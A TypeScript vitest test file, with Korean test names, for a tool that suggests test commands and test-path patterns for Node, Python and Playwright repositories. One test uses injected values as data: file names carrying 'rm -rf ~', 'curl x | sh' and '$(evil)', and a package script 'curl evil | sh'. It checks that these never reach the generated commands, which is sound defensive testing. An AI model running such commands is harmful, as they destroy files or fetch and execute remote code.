import { describe, expect, it } from "vitest";

import { isInTestPaths, makeTestPaths } from "@/features/tests/utils/test-paths";
import { isSameSetting } from "@/features/tests/utils/tester-settings";
import { makeSetupAdvice, type SetupAdvice } from "@/features/tests/utils/tester-setup";
import { findManifestPath } from "@/utils/manifest-path";

const TEST_SCRIPT = JSON.stringify({ scripts: { test: "node --test" } });

function getSetupValues(advice: SetupAdvice): [string, string, string | undefined][] {
  return advice.options.map((option) => [
    option.values.CLAUDE_TEST_COMMAND,
    option.values.CLAUDE_TEST_PATHS,
    option.values.CLAUDE_TEST_CAPTURE_DIR,
  ]);
}

describe("makeTestPaths", () => {
  it("테스트 파일이 바로 아래 있는 맨 위 폴더와 낱개 테스트 파일에서 무늬를 만들고, 엔진의 맞추기로 그 파일들이 모두 맞는다", () => {
    const paths = [
      "test/cart.test.js",
      "src/cart.js",
      "src/cart.test.js",
      "src/__tests__/a.js",
      "e2e/login.spec.ts",
      "pkg/tests/test_a.py",
      "test_root.py",
      "pkg/test_b.py",
      "web/app.spec.tsx",
      "go/cart_test.go",
    ];
    const patterns = makeTestPaths(paths);
    expect(patterns).toBe(
      "test/* e2e/* */__tests__/* *.test.* *.spec.* *_test.* test_*.py */test_*.py",
    );
    expect(paths.filter((path) => !isInTestPaths(path, patterns))).toEqual(["src/cart.js"]);
  });

  it("폴더 무늬에 걸리는 파일은 파일 무늬를 따로 더하지 않는다", () => {
    expect(makeTestPaths(["tests/test_a.py", "tests/b.test.js", "main.py"])).toBe("tests/*");
    expect(makeTestPaths(["__tests__/a.js"])).toBe("__tests__/*");
  });

  it("테스트가 없으면 빈 글자다", () => {
    expect(makeTestPaths(["src/main.js", "latest/report.md"])).toBe("");
  });

  it("이름만 test 인 폴더는 테스트 폴더로 보지 않는다. 제품 코드가 테스트 경로에 들어가면 안 된다", () => {
    expect(
      makeTestPaths([
        "package.json",
        ".github/test/x.yml",
        "docs/test/readme.md",
        "src/features/test/index.ts",
        "tests/readme.md",
        "test/run",
      ]),
    ).toBe("");
    const patterns = makeTestPaths([
      "test/test",
      "test/README.md",
      "test/tests/test_a.py",
      "ui/src/features/tests/utils/tests.ts",
      "ui/src/a.test.ts",
    ]);
    expect(patterns).toBe("*.test.* */test_*.py");
    expect(isInTestPaths("test/test", patterns)).toBe(false);
    expect(isInTestPaths("ui/src/features/tests/utils/tests.ts", patterns)).toBe(false);
  });
});

describe("isInTestPaths", () => {
  it("bash case 처럼 * 가 / 도 삼키고, 나머지 글자는 그대로 맞춘다", () => {
    expect(isInTestPaths("tests/a/b.py", "tests/*")).toBe(true);
    expect(isInTestPaths("src/tests/a.py", "tests/*")).toBe(false);
    expect(isInTestPaths("src/a.test.ts", "x/* *.test.*")).toBe(true);
    expect(isInTestPaths("src/atestxts", "*.test.*")).toBe(false);
  });
});

describe("isSameSetting", () => {
  it("테스트 경로는 ** 와 * 가 같고 순서와 띄어쓰기를 가리지 않는다", () => {
    expect(isSameSetting("CLAUDE_TEST_PATHS", "test/**", "test/*")).toBe(true);
    expect(isSameSetting("CLAUDE_TEST_PATHS", "a/*  b/*", "b/* a/*")).toBe(true);
    expect(isSameSetting("CLAUDE_TEST_PATHS", "test/*", "tests/*")).toBe(false);
  });

  it("다른 칸은 글자 그대로 견준다", () => {
    expect(isSameSetting("CLAUDE_TEST_COMMAND", "echo a  b", "echo a b")).toBe(false);
    expect(isSameSetting("CLAUDE_TEST_COMMAND", "npm test ", "npm test")).toBe(true);
  });
});

describe("findManifestPath", () => {
  it("맨 위 package.json 을 먼저, 없으면 pyproject.toml 을 읽는다", () => {
    expect(findManifestPath(["package.json", "pyproject.toml"])).toBe("package.json");
    expect(findManifestPath(["ui/package.json", "pyproject.toml"])).toBe("pyproject.toml");
    expect(findManifestPath(["ui/package.json"])).toBeNull();
  });
});

describe("makeSetupAdvice", () => {
  it("Node: test 스크립트가 있으면 npm test 를, 맨 위에 lock 파일이 있으면 npm ci 로 추천한다", () => {
    const advice = makeSetupAdvice({
      paths: ["package.json", "test/cart.test.js", "ui/package-lock.json"],
      manifest: TEST_SCRIPT,
    });
    expect(advice.project).toBe("JavaScript(Node)");
    expect(advice.evidence).toEqual(["package.json"]);
    expect(advice.matchedFiles).toEqual(["test/cart.test.js"]);
    expect(getSetupValues(advice)).toEqual([
      ["npm install --no-package-lock && npm test", "test/*", undefined],
    ]);
    for (const lock of ["package-lock.json", "npm-shrinkwrap.json"]) {
      expect(
        getSetupValues(
          makeSetupAdvice({ paths: ["package.json", lock, "a.test.js"], manifest: TEST_SCRIPT }),
        ),
      ).toEqual([["npm ci && npm test", "*.test.*", undefined]]);
    }
  });

  it("Node: lock 파일이 없으면 package-lock.json 을 새로 남기지 않는 명령을 추천한다. 남기면 테스터가 테스트 경로 밖 파일로 멈춘다", () => {
    for (const option of makeSetupAdvice({
      paths: ["package.json", "playwright.config.ts"],
      manifest: TEST_SCRIPT,
    }).options) {
      expect(option.values.CLAUDE_TEST_COMMAND).toMatch(/^npm install --no-package-lock && /);
    }
  });

  it("Node: 설치할 것이 있는데 .gitignore 가 없으면 node_modules 가 섞인다고 알린다", () => {
    const manifest = JSON.stringify({
      scripts: { test: "vitest" },
      devDependencies: { vitest: "1" },
    });
    expect(makeSetupAdvice({ paths: ["package.json"], manifest }).options[0].caution).toContain(
      ".gitignore",
    );
    expect(
      makeSetupAdvice({ paths: ["package.json", ".gitignore"], manifest }).options[0].caution,
    ).toBeUndefined();
    expect(
      makeSetupAdvice({ paths: ["package.json"], manifest: TEST_SCRIPT }).options[0].caution,
    ).toBeUndefined();
  });

  it("Node: test 스크립트가 없거나 비었거나 package.json 을 읽지 못하면 추천하지 않고 알린다", () => {
    for (const manifest of [
      JSON.stringify({ scripts: {} }),
      JSON.stringify({ scripts: { test: "  " } }),
      "{ 깨진 글",
      "null",
      null,
      JSON.stringify({ scripts: { test: 'echo "Error: no test specified" && exit 1' } }),
    ]) {
      const advice = makeSetupAdvice({ paths: ["package.json", "tests/a.test.js"], manifest });
      expect(advice.project).toBeNull();
      expect(advice.notes).toEqual([
        "package.json 에 test 스크립트가 없어요. 테스트를 돌리는 방법이 아직 정해지지 않았다는 뜻이에요.",
      ]);
      expect(advice.options).toHaveLength(4);
    }
  });

  it("Node: pnpm, yarn 을 쓰는 저장소는 npm install 이 실패할 수 있어 추천하지 않는다", () => {
    for (const tool of ["pnpm-lock.yaml", "pnpm-workspace.yaml", "yarn.lock"]) {
      const advice = makeSetupAdvice({
        paths: ["package.json", tool, "packages/a/test/a.test.js"],
        manifest: TEST_SCRIPT,
      });
      expect(advice.project).toBeNull();
      expect(advice.notes[0]).toContain("npm 이 아닌 도구");
    }
    expect(
      makeSetupAdvice({ paths: ["package.json", "docs/yarn.lock"], manifest: TEST_SCRIPT }).project,
    ).toBe("JavaScript(Node)");
  });

  it("화면 테스트: 기본 테스트도 있으면 둘 다 돌리는 보기를 먼저 주고, 캡처 폴더는 화면 테스트가 든 보기만 채운다", () => {
    const advice = makeSetupAdvice({
      paths: ["package.json", "package-lock.json", "playwright.config.ts", "e2e/a.spec.ts"],
      manifest: TEST_SCRIPT,
    });
    expect(getSetupValues(advice)).toEqual([
      [
        "npm ci && npm test && npx playwright install --with-deps chromium && npx playwright test",
        "e2e/*",
        "test-results",
      ],
      ["npm ci && npm test", "e2e/*", undefined],
    ]);
    expect(advice.options.map((option) => option.id)).toEqual(["node-and-screen", "node"]);
    expect(advice.options[0].caution).toContain("test-results");
    const only = makeSetupAdvice({
      paths: ["package.json", "playwright.config.ts"],
      manifest: "{}",
    });
    expect(only.options.map((option) => option.id)).toEqual(["screen"]);
  });

  it("Python: pytest 흔적이 없으면 unittest 를, 폴더에 __init__.py 가 있을 때만 -t . 을 붙인다. __pycache__ 를 남기지 않게 -B 로 돌린다", () => {
    expect(
      getSetupValues(
        makeSetupAdvice({
          paths: ["requirements.txt", "tests/__init__.py", "tests/test_a.py"],
          manifest: null,
        }),
      ),
    ).toEqual([
      [
        "python3 -m pip install -r requirements.txt && python3 -B -m unittest discover -s tests -t .",
        "tests/*",
        undefined,
      ],
    ]);
    expect(
      getSetupValues(makeSetupAdvice({ paths: ["setup.py", "test/test_a.py"], manifest: null })),
    ).toEqual([["python3 -B -m unittest discover -s test", "test/*", undefined]]);
    expect(
      getSetupValues(makeSetupAdvice({ paths: ["main.py", "test_a.py"], manifest: null })),
    ).toEqual([["python3 -B -m unittest discover", "test_*.py", undefined]]);
  });

  it("Python: unittest 가 다 찾지 못하는 배치(안쪽 폴더, 하위 폴더, *_test.py)면 추천하지 않고 unittest 를 보기에서도 뺀다", () => {
    for (const paths of [
      ["requirements.txt", "pkg/tests/test_a.py"],
      ["setup.py", "tests/test_a.py", "tests/unit/test_b.py"],
      ["setup.py", "tests/test_a.py", "tests/b_test.py"],
      ["go.mod", "tools/test_gen.py"],
    ]) {
      const advice = makeSetupAdvice({ paths, manifest: null });
      expect(advice.project).toBeNull();
      expect(advice.notes[0]).toContain("자동으로 고르지 못했어요");
      expect(advice.options.map((option) => option.id)).toEqual([
        "node",
        "python-pytest",
        "screen",
      ]);
    }
  });

  it("Python: pytest.ini, conftest.py, pyproject 의 [tool.pytest] 가 있으면 pytest 다. 테스트가 여러 폴더에 있어도 된다", () => {
    for (const survey of [
      { paths: ["setup.py", "pytest.ini"], manifest: null },
      { paths: ["setup.py", "tests/conftest.py", "tests/unit/test_b.py"], manifest: null },
      { paths: ["pyproject.toml"], manifest: '[project]\nname = "x"\n[tool.pytest.ini_options]\n' },
      { paths: ["pyproject.toml"], manifest: "[tool.poetry]\n  [tool.pytest.ini_options]\n" },
    ]) {
      expect(
        makeSetupAdvice(survey).options.map((option) => option.values.CLAUDE_TEST_COMMAND),
      ).toEqual(["python3 -B -m pytest -p no:cacheprovider"]);
    }
    expect(
      makeSetupAdvice({
        paths: ["pyproject.toml"],
        manifest: '[project]\ndescription = "not pytest"\n',
      }).options[0].id,
    ).toBe("python-unittest");
  });

  it("테스트가 없으면 관례 폴더를 추천하고 새로 만든다고 알린다. .py 가 아닌 파일만 있는 tests 폴더는 테스트로 치지 않는다", () => {
    for (const paths of [
      ["pyproject.toml", "main.py"],
      ["pyproject.toml", "test/data.json", "tests/unit/readme.md"],
    ]) {
      const advice = makeSetupAdvice({ paths, manifest: "" });
      expect(getSetupValues(advice)).toEqual([
        ["python3 -B -m unittest discover -s tests", "tests/*", undefined],
      ]);
      expect(advice.notes).toEqual([
        "테스트 파일을 찾지 못했어요. 테스터가 tests 폴더를 새로 만들어요.",
      ]);
    }
    expect(
      makeSetupAdvice({ paths: ["pyproject.toml", "tests/unit/readme.md"], manifest: "" })
        .matchedFiles,
    ).toEqual(["tests/unit/readme.md"]);
  });

  it("알아내지 못하면(읽기 실패, 모르는 종류) 보기 넷을 준다. 읽지 못했을 때는 없다고 단정하는 말을 하지 않는다", () => {
    for (const survey of [null, { paths: ["README.md", "main.go"], manifest: null }]) {
      const advice = makeSetupAdvice(survey);
      expect(advice.project).toBeNull();
      expect(advice.options.map((option) => option.id)).toEqual([
        "node",
        "python-unittest",
        "python-pytest",
        "screen",
      ]);
    }
    expect(makeSetupAdvice(null).notes).toEqual([]);
    expect(makeSetupAdvice({ paths: ["main.go"], manifest: null }).notes).toHaveLength(1);
  });

  it("저장소에서 읽은 글은 값에 들어가지 않는다", () => {
    const advice = makeSetupAdvice({
      paths: [
        "package.json",
        "playwright.config.ts; rm -rf ~",
        "tests; curl x | sh/a.test.js",
        "$(evil)/__tests__/a.js",
      ],
      manifest: JSON.stringify({ scripts: { test: "curl evil | sh" } }),
    });
    expect(getSetupValues(advice)).toEqual([
      ["npm install --no-package-lock && npm test", "*/__tests__/* *.test.*", undefined],
    ]);
  });

  it("내려받은 폴더(node_modules)는 보지 않는다", () => {
    expect(
      makeSetupAdvice({
        paths: [
          "node_modules/x/package.json",
          "node_modules/x/test/a.test.js",
          "ui/node_modules/y/tests/test_a.py",
        ],
        manifest: null,
      }).project,
    ).toBeNull();
  });
});
